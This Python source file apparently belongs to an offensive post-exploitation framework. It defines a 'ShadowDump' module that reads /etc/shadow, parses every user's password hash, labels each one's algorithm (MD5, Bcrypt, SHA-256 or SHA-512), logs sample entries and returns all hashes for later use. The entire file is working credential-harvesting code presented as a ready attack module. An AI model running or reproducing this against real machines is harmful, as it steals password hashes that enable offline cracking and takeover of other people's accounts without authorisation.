import os
from typing import Optional, Dict, Any, List
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class ShadowDump:
    def __init__(self, logger=None):
        self.name = "Shadow Dump"
        self.description = "Extract real password hashes from /etc/shadow"
        self.target_os = "Linux"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def extract(self) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "hashes": []
        }
        
        try:
            if self.logger:
                self.logger.log(f"Dumping /etc/shadow hashes", LogLevel.WARNING, indent=1)
            
            shadow_data = self._read_shadow_file()
            
            if shadow_data:
                results["status"] = "successful"
                results["details"]["hashes_extracted"] = True
                results["details"]["user_count"] = len(shadow_data)
                results["hashes"] = shadow_data
                results["details"]["hashes"] = shadow_data
                
                if self.logger:
                    self.logger.log(f"Extracted {len(shadow_data)} password hashes", LogLevel.SUCCESS, indent=2)
                    for entry in shadow_data[:3]:
                        algo = entry.get('algorithm', 'Unknown')
                        user = entry.get('username', 'unknown')
                        self.logger.log(f"Hash: {user} ({algo})", LogLevel.INFO, indent=3)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Unable to read /etc/shadow"
                if self.logger:
                    self.logger.log("Failed to read /etc/shadow", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _read_shadow_file(self) -> Optional[list]:
        try:
            shadow_file = "/etc/shadow"
            
            if not os.path.exists(shadow_file):
                return None
            
            with open(shadow_file, 'r') as f:
                shadow_contents = f.readlines()
            
            hashes = self._parse_shadow_entries(shadow_contents)
            return hashes
            
        except:
            return None
    
    def _parse_shadow_entries(self, entries: list) -> list:
        hashes = []
        
        for entry in entries:
            if entry.strip() and ':' in entry:
                parts = entry.split(':')
                if len(parts) >= 2:
                    hashes.append({
                        "username": parts[0],
                        "hash": parts[1],
                        "algorithm": self._identify_hash_type(parts[1]),
                        "last_change": parts[2] if len(parts) > 2 else "unknown"
                    })
        
        return hashes
    
    def _identify_hash_type(self, hash_str: str) -> str:
        if hash_str.startswith('$1$'):
            return "MD5"
        elif hash_str.startswith('$2'):
            return "Bcrypt"
        elif hash_str.startswith('$5$'):
            return "SHA-256"
        elif hash_str.startswith('$6$'):
            return "SHA-512"
        else:
            return "Unknown"

post_module = ShadowDump()
